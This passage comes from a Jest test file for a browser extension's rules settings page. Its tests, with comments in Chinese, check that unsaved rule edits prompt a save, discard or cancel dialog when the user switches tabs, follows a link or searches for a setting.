    expect(scrolled).toEqual([]);
  });
});

// 改到一半時換分頁、離開這一頁都會把表單收掉。以前是無聲丟掉；搜尋設定會替使用者換分頁，
// 更看不出來，所以和「API 設定」一樣先問
describe("Options Rules unsaved changes", () => {
  const { DEFAULT_RULE, GLOBLA_RULE } = jest.requireActual("../../config");
  const mockAddRule = jest.fn();

  const $ = (selector) => document.querySelector(selector);
  const byText = (selector, text) => {
    const found = [...document.querySelectorAll(selector)].find(
      (item) => item.textContent.trim() === text
    );
    if (!found) {
      throw new Error(`Unable to find ${selector} ${text}`);
    }
    return found;
  };
  const press = async (selector, text) => {
    await act(async () => {
      byText(selector, text).click();
    });
    await flushEffects();
  };
  const later = async (ms) => {
    await act(async () => {
      await new Promise((resolve) => setTimeout(resolve, ms));
    });
  };

  const currentTab = () => $('[role="tab"][aria-selected="true"]').textContent;
  // 對話框關掉後要等淡出動畫跑完才會從畫面上拿掉
  const dialog = () => $('[role="dialog"]');
  const answer = (text) => press('[role="dialog"] button', text);

  const change = async (name, value) => {
    await act(async () => {
      Simulate.change($(`main [name="${name}"]`), { target: { name, value } });
    });
  };
  // 「個人規則」點開一條、按「編輯」、改一格
  const editPersonalRule = async (value = ".article") => {
    await press('[role="tab"]', "personal_rules");
    await press("main p", "example.com");
    await press("main button", "edit");
    await change("rootsSelector", value);
  };

  let view;
  const openPage = () => {
    view = renderRules("main");
  };

  beforeEach(() => {
    jest.clearAllMocks();
    mockI18nText = (key) =>
      key === "unsaved_rule_message" ? "unsaved: {name}" : key;
    window.history.replaceState(null, "", "#/rules");
    useRules.mockReturnValue({
      list: [
        { ...DEFAULT_RULE, pattern: "example.com" },
        { ...DEFAULT_RULE, pattern: "example.org" },
        { ...GLOBLA_RULE },
      ],
      put: mockPutRule,
      add: mockAddRule,
    });
    mockSubRules = createSubRules({ selectedRules: [] });
    useSubRules.mockImplementation(() => mockSubRules);
    useSyncCaches.mockReturnValue({
      dataCaches: {},
      updateDataCache: mockUpdateDataCache,
      deleteDataCache: mockDeleteDataCache,
      reloadSync: mockReloadSync,
    });
  });

  afterEach(() => {
    stopRevealing();
    view.unmount();
    mockI18nText = mockI18nKeys;
    window.history.replaceState(null, "", "/");
  });

  test("按了「編輯」但沒改：直接換分頁，不問", async () => {
    openPage();
    await press("main button", "edit");
    await press('[role="tab"]', "personal_rules");

    expect(dialog()).toBeNull();
    expect(currentTab()).toBe("personal_rules");
  });

  test("改了還沒儲存就按別的分頁：先問，取消就留在原地、內容還在", async () => {
    openPage();
    await editPersonalRule();
    await press('[role="tab"]', "global_rule");

    expect(dialog().textContent).toContain("unsaved_changes_title");
    expect(dialog().textContent).toContain("unsaved: example.com");
    expect(currentTab()).toBe("personal_rules");

    await answer("cancel");
    expect(currentTab()).toBe("personal_rules");
    expect($('[name="rootsSelector"]').value).toBe(".article");
    expect(mockPutRule).not.toHaveBeenCalled();
  });

  test("捨棄變更：換過去，沒有存", async () => {
    openPage();
    await editPersonalRule();
    await press('[role="tab"]', "global_rule");
    await answer("discard_changes");

    expect(currentTab()).toBe("global_rule");
    expect(mockPutRule).not.toHaveBeenCalled();
  });

  // 規則存好、別的分頁改了、匯入同一條時，規則會換成新的物件
  const replaceRule = async (pattern, changes) => {
    const { list, ...rules } = useRules();
    useRules.mockReturnValue({
      ...rules,
      list: list.map((rule) =>
        rule.pattern === pattern ? { ...rule, ...changes } : rule
      ),
    });
    await act(async () => view.rerender());
    await flushEffects();
  };
  const field = (name) => $(`main [name="${name}"]`);

  test("改到一半按標題列的開關：只換啟用狀態，剛打的字還在，存的時候兩個都對", async () => {
    openPage();
    await editPersonalRule();
    await act(async () => {
      $('[aria-label="Toggle personal rule example.com"]').click();
    });
    expect(mockPutRule).toHaveBeenCalledWith("example.com", { enabled: false });
    await replaceRule("example.com", { enabled: false });

    expect(field("rootsSelector").value).toBe(".article");
    mockPutRule.mockClear();
    await press("main button", "save");
    expect(mockPutRule).toHaveBeenCalledWith(
      "example.com",
      expect.objectContaining({ rootsSelector: ".article", enabled: false })
    );
  });

  test("別處改了同一條：沒動過的欄位跟著換，動過的留著；取消就看到新的", async () => {
    openPage();
    await editPersonalRule();
    await replaceRule("example.com", {
      rootsSelector: ".from-sync",
      ignoreSelector: ".ads",
    });
    expect(field("rootsSelector").value).toBe(".article");
    expect(field("ignoreSelector").value).toBe(".ads");

    await press("main button", "cancel");
    expect(field("rootsSelector").value).toBe(".from-sync");
    expect(field("ignoreSelector").value).toBe(".ads");
  });

  test("沒有在改的時候，別處改了什麼就顯示什麼，換分頁也不問", async () => {
    openPage();
    await press('[role="tab"]', "personal_rules");
    await press("main p", "example.com");
    await press("main button", "edit");
    await replaceRule("example.com", { rootsSelector: ".from-sync" });
    expect(field("rootsSelector").value).toBe(".from-sync");

    await press('[role="tab"]', "global_rule");
    expect(dialog()).toBeNull();
    expect(currentTab()).toBe("global_rule");
  });

  test("改到一半收起來：再打開內容還在；收著時換分頁也會問", async () => {
    openPage();
    await editPersonalRule();
    await press("main p", "example.com");
    await press("main p", "example.com");
    expect(field("rootsSelector").value).toBe(".article");
    expect(field("rootsSelector").disabled).toBe(false);

    await press("main p", "example.com");
    await press('[role="tab"]', "global_rule");
    expect(dialog().textContent).toContain("unsaved: example.com");
    await answer("save_and_continue");
    expect(mockPutRule).toHaveBeenCalledWith(
      "example.com",
      expect.objectContaining({ rootsSelector: ".article" })
    );
  });

  test("收著的那一條網址是空的、存不了：打開它，看得到原因", async () => {
    openPage();
    await editPersonalRule();
    await change("pattern", "");
    await press("main p", "example.com");
    const summary = () =>
      byText("main p", "example.com").closest(".MuiAccordionSummary-root");
    expect(summary().getAttribute("aria-expanded")).toBe("false");

    await press('[role="tab"]', "global_rule");
    await answer("save_and_continue");
    expect(mockPutRule).not.toHaveBeenCalled();
    expect(currentTab()).toBe("personal_rules");
    expect(summary().getAttribute("aria-expanded")).toBe("true");
    expect($("main").textContent).toContain("error_cant_be_blank");
  });

  test("沒有改就收起來：表單照樣拿掉，不必一直留著", async () => {
    openPage();
    await press('[role="tab"]', "personal_rules");
    await press("main p", "example.com");
    await press("main button", "edit");
    await press("main p", "example.com");
    expect(field("rootsSelector")).toBeNull();
  });

  test("改到一半又去新增別的網站：篩選時正在改的那一條留著", async () => {
    openPage();
    await editPersonalRule();
    await press("main button", "add");
    await act(async () => {
      Simulate.change($('main [name="pattern"]'), {
        target: { name: "pattern", value: "foo.test" },
      });
    });
    await later(600);
    const titles = () =>
      [...document.querySelectorAll("main .MuiAccordionSummary-root p")].map(
        (item) => item.textContent
      );
    expect(titles()).toEqual(["example.com"]);
    const [, edited] = document.querySelectorAll('[name="rootsSelector"]');
    expect(edited.value).toBe(".article");
  });

  test("儲存並繼續：存好再換過去；同時改了兩條就兩條都存", async () => {
    openPage();
    await editPersonalRule();
    await press("main p", "example.org");
    await press("main button", "edit");
    await act(async () => {
      const [, second] = document.querySelectorAll('[name="rootsSelector"]');
      Simulate.change(second, {
        target: { name: "rootsSelector", value: ".post" },
      });
    });
    await press('[role="tab"]', "subscribe_rules");
    expect(dialog().textContent).toContain(
      "unsaved: example.comimport_setting_list_separatorexample.org"
    );

    await answer("save_and_continue");
    expect(currentTab()).toBe("subscribe_rules");
    expect(
      mockPutRule.mock.calls.map(([pattern, rule]) => [
        pattern,
        rule.rootsSelector,
      ])
    ).toEqual([
      ["example.com", ".article"],
      ["example.org", ".post"],
    ]);
  });

  test("新增到一半、網址還沒填：存不了就留在原地，捲到那一格看得到原因", async () => {
    openPage();
    await press('[role="tab"]', "personal_rules");
    await press("main button", "add");
    await change("rootsSelector", ".article");
    await press('[role="tab"]', "global_rule");
    expect(dialog().textContent).toContain("unsaved: personal_rules");

    const scrolled = [];
    $('[name="pattern"]').scrollIntoView = () => scrolled.push("pattern");
    await answer("save_and_continue");
    expect(currentTab()).toBe("personal_rules");
    expect(mockAddRule).not.toHaveBeenCalled();
    expect($("main").textContent).toContain("error_cant_be_blank");
    expect($('[name="rootsSelector"]').value).toBe(".article");
    expect(scrolled).toEqual(["pattern"]);
  });

  describe("頁內連結（側欄、搜尋結果）", () => {
    let link;
    beforeEach(() => {
      link = document.createElement("a");
      link.textContent = "link";
      document.body.appendChild(link);
    });
    afterEach(() => link.remove());

    // jsdom 晚一點才換網址
    const follow = async (href) => {
      link.setAttribute("href", href);
      await press("a", "link");
      await later(20);
    };

    test("到別頁之前先問；儲存並繼續時先寫好規則才離開", async () => {
      openPage();
      const order = [];
      mockPutRule.mockImplementation(() =>
        order.push(`存規則，還在 ${window.location.hash}`)
      );
      await press("main button", "edit");
      await change("rootsSelector", ".article");
      await follow("#/?focus=thirdPartyConsent");
      expect(window.location.hash).toBe("#/rules");
      expect(dialog().textContent).toContain("unsaved: global_rule");

      await answer("save_and_continue");
      await later(20);
      expect(order).toEqual(["存規則，還在 #/rules"]);
      expect(window.location.hash).toBe("#/?focus=thirdPartyConsent");
    });

    test("還在這一頁的連結不會收掉表單，不問", async () => {
      openPage();
      await press("main button", "edit");
      await change("rootsSelector", ".article");
      await follow("#/rules?focus=ignoreSelector");
      expect(dialog()).toBeNull();
      expect(window.location.hash).toBe("#/rules?focus=ignoreSelector");
    });
  });

  // 和 revealSetting.js 合起來：搜尋「AI 專業術語」（收在全域規則的「更多」裡）
  test("搜尋設定要換分頁時也問；取消就什麼都不標，捨棄後才標出那一格", async () => {
    openPage();
    const marked = () => $("[data-setting-focus]");
    const reveal = () =>
      act(async () => {
        revealSetting({ name: "aiTerms" }, { samePage: true });
      });
    await editPersonalRule();
    await reveal();
    await later(300);
    expect(dialog()).not.toBeNull();
    expect(currentTab()).toBe("personal_rules");

    await answer("cancel");
    await later(600);
    expect(dialog()).toBeNull();
    expect(marked()).toBeNull();
    expect($('[name="rootsSelector"]').value).toBe(".article");

    await reveal();
    await later(300);
    await answer("discard_changes");
    // 收掉對話框、換好分頁才會標；電腦忙的時候要比較久
    for (let i = 0; i < 25 && !marked(); i += 1) {
      await later(200);
    }
    expect(currentTab()).toBe("global_rule");
    expect(marked().contains($('main [name="aiTerms"]'))).toBe(true);
  });
});
